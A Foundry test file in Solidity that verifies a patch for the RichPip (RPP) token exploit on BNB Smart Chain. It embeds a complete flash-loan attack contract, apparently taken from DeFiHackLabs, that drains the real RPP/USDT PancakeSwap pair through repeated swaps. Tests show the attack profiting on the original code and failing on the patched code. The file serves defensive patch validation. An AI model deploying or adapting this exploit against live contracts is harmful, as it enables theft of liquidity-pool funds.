// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the RichPip (RPP) exploit (BSC, Nov 2024).
//
// The fix (patch/fix.diff): autoLiquidityPairTokens() no longer burns RPP out of the
// PancakeSwap pair (`_recordBurn(uniswapV2Pair, amountToBurn)`) and no longer calls
// `pair.sync()`. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/RichPipToken.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-11-RPP_exp --match-path test/RPP_patch.sol -vv

address constant P_PANCAKE_V3_POOL = 0x36696169C63e42cd08ce11f5deeBbCeBae652050;
address constant P_PANCAKE_V2_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant P_BSC_USD = 0x55d398326f99059fF775485246999027B3197955;
address constant P_RPP_TOKEN = 0x7d1a69302D2A94620d5185f2d80e065454a35751;
address constant P_PAIR = 0x7F42d51DB070454251c2B0B6922128BB2cf768E9;

/// The DeFiHackLabs attack from test/RPP_exp.sol (AttackContract), unchanged except for
/// one log line before the repayment, so it can run against both versions.
contract RPPAttacker {
    address attacker;
    uint256 borrowedAmount = 1_200_000_000_000_000_000_000_000;

    constructor() {
        attacker = msg.sender;
    }

    function start() public {
        IERC20(P_BSC_USD).approve(P_PANCAKE_V2_ROUTER, type(uint256).max);
        IERC20(P_RPP_TOKEN).approve(P_PANCAKE_V2_ROUTER, type(uint256).max);

        IPancakeV3PoolActions(P_PANCAKE_V3_POOL).flash(address(this), borrowedAmount, 0, "");

        IERC20(P_BSC_USD).transfer(attacker, IERC20(P_BSC_USD).balanceOf(address(this)));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        uint256 times = 1450;
        for (uint256 i = 0; i < times; i++) {
            address[] memory path = new address[](2);
            path[0] = P_BSC_USD;
            path[1] = P_RPP_TOKEN;
            IPancakeRouter(payable(P_PANCAKE_V2_ROUTER)).swapTokensForExactTokens(
                99_999_999_999_999_999_999_999,
                1_200_000_000_000_000_000_000_000,
                path,
                address(this),
                block.timestamp + 100_000_000
            );
        }
        console.log("after corner: attacker USDT", IERC20(P_BSC_USD).balanceOf(address(this)) / 1e18);
        console.log("after corner: pair USDT / RPP", IERC20(P_BSC_USD).balanceOf(P_PAIR) / 1e18,
            IERC20(P_RPP_TOKEN).balanceOf(P_PAIR) / 1e18);

        while (true) {
            uint256 rppBalance = IERC20(P_RPP_TOKEN).balanceOf(address(this));
            address[] memory path = new address[](2);
            path[0] = P_RPP_TOKEN;
            path[1] = P_BSC_USD;
            IPancakeRouter(payable(P_PANCAKE_V2_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
                99_999_999_999_999_999_999_999, 0, path, address(this), block.timestamp + 100_000_000
            );
            if (rppBalance <= 134_160_000_000_000_000_000_000_214) break;
        }

        console.log("before repay: attacker USDT", IERC20(P_BSC_USD).balanceOf(address(this)) / 1e18);
        console.log("before repay: pair USDT / RPP", IERC20(P_BSC_USD).balanceOf(P_PAIR) / 1e18,
            IERC20(P_RPP_TOKEN).balanceOf(P_PAIR) / 1e18);
        IERC20(P_BSC_USD).transfer(P_PANCAKE_V3_POOL, borrowedAmount + fee0);
    }

    receive() external payable {}
}

contract RPPPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7d1a69302d2a94620d5185f2d80e065454a35751.hex";
    IERC20 constant USDT = IERC20(P_BSC_USD);
    IERC20 constant RPP = IERC20(P_RPP_TOKEN);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 43_752_882 - 1);
        vm.label(P_RPP_TOKEN, "RPP");
        vm.label(P_PAIR, "RPP/USDT pair");
        vm.label(P_BSC_USD, "USDT");
    }

    function _applyPatch() internal {
        vm.etch(P_RPP_TOKEN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (RPPAttacker) {
        return new RPPAttacker{salt: bytes32(uint256(0x5050))}();
    }

    /// Control: on the original code the attack drains the pair's USDT.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairUsdtBefore = USDT.balanceOf(P_PAIR);
        uint256 mineBefore = USDT.balanceOf(address(this));
        _newAttacker().start();
        uint256 profit = USDT.balanceOf(address(this)) - mineBefore;
        emit log_named_decimal_uint("vulnerable: attacker profit USDT", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(P_PAIR), 18);
        assertGt(profit, 9_000e18, "the original code pays the attacker");
        assertLt(USDT.balanceOf(P_PAIR), pairUsdtBefore, "the pair loses USDT");
    }

    /// The patched token: the same attack cannot repay its flash loan; the pool keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(P_PAIR);
        uint256 pairRppBefore = RPP.balanceOf(P_PAIR);
        uint256 supplyBefore = RPP.totalSupply();
        uint256 mineBefore = USDT.balanceOf(address(this));
        RPPAttacker attacker = _newAttacker();

        vm.expectRevert("BEP20: transfer amount exceeds balance");
        attacker.start();

        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT.balanceOf(P_PAIR), 18);
        assertEq(USDT.balanceOf(P_PAIR), pairUsdtBefore, "pair keeps its USDT");
        assertEq(RPP.balanceOf(P_PAIR), pairRppBefore, "pair keeps its RPP");
        assertEq(RPP.totalSupply(), supplyBefore, "nothing burned");
        assertEq(USDT.balanceOf(address(this)), mineBefore, "attacker gains nothing");
    }

    /// The patched token still trades: a buy and a sell through the router work, the sell pays
    /// the 12% fee (half burned from the seller, half to feeReciever), and the pair's RPP
    /// reserve grows by exactly what it received - nothing is burned out of it.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(P_BSC_USD, user, 100e18);

        address[] memory buyPath = new address[](2);
        buyPath[0] = P_BSC_USD;
        buyPath[1] = P_RPP_TOKEN;
        address[] memory sellPath = new address[](2);
        sellPath[0] = P_RPP_TOKEN;
        sellPath[1] = P_BSC_USD;

        vm.startPrank(user, user);
        USDT.approve(P_PANCAKE_V2_ROUTER, type(uint256).max);
        RPP.approve(P_PANCAKE_V2_ROUTER, type(uint256).max);

        IPancakeRouter(payable(P_PANCAKE_V2_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1e18, 0, buyPath, user, block.timestamp
        );
        uint256 bought = RPP.balanceOf(user);
        assertGt(bought, 0, "buy delivered RPP");

        uint256 sellAmount = bought / 2;
        uint256 pairRppBefore = RPP.balanceOf(P_PAIR);
        uint256 supplyBefore = RPP.totalSupply();
        uint256 usdtBefore = USDT.balanceOf(user);
        IPancakeRouter(payable(P_PANCAKE_V2_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            sellAmount, 0, sellPath, user, block.timestamp
        );
        vm.stopPrank();

        uint256 fee = sellAmount * 12 / 100;
        uint256 burnFee = fee * 50 / 100;
        emit log_named_decimal_uint("patched: RPP bought for 1 USDT", bought, 18);
        emit log_named_decimal_uint("patched: USDT received for the sell", USDT.balanceOf(user) - usdtBefore, 18);
        assertGt(USDT.balanceOf(user), usdtBefore, "sell paid USDT");
        assertEq(RPP.balanceOf(user), bought - sellAmount, "seller debited exactly the sold amount");
        assertEq(RPP.balanceOf(P_PAIR), pairRppBefore + sellAmount - fee, "pair got the net amount, nothing burned from it");
        assertEq(RPP.totalSupply(), supplyBefore - burnFee, "only the fee's burn share leaves the supply");
        (uint112 r0, uint112 r1,) = IPancakePair(P_PAIR).getReserves();
        assertEq(uint256(r1), RPP.balanceOf(P_PAIR), "RPP reserve matches the pair balance");
        assertEq(uint256(r0), USDT.balanceOf(P_PAIR), "USDT reserve matches the pair balance");
    }
}
